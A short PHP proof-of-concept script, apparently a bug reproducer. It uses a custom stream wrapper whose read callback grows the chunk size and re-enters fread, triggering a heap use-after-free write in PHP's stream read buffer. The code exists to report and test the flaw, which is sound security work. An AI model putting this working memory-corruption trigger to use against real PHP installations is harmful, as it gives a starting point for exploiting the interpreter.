<?php
/* Variant of GH-25862: a userland stream callback grows stream->chunk_size
 * during _php_stream_fill_read_buffer().  beed61d2 fixed only the read-filter
 * branch (chunk_buf size); the no-read-filter branch still hands
 * stream->readbuf+writepos to ops->read(), and the nested call triggered by the
 * callback reallocs (frees) that very buffer -> heap-use-after-free WRITE. */
class W {
    public $context;
    private bool $reentered = false;

    public function stream_open($path, $mode, $options, &$opened_path) {
        return true;
    }

    public function stream_read($count) {
        global $fp;
        if (!$this->reentered) {
            $this->reentered = true;
            /* same primitive as the GH-25862 PoC: grow the chunk size from a
             * stream callback that runs inside _php_stream_fill_read_buffer() */
            stream_set_chunk_size($fp, 65536);
            /* re-enter the stream: the nested fill_read_buffer() reallocates
             * stream->readbuf, freeing the buffer the outer fill_read_buffer()
             * is currently passing to ops->read() */
            $nested = fread($fp, 1000);
        }
        return str_repeat('A', 100);
    }

    public function stream_eof() {
        return false;
    }
}

stream_wrapper_register('bomb', 'W');
$fp = fopen('bomb://', 'r');
var_dump(strlen(fread($fp, 10)));
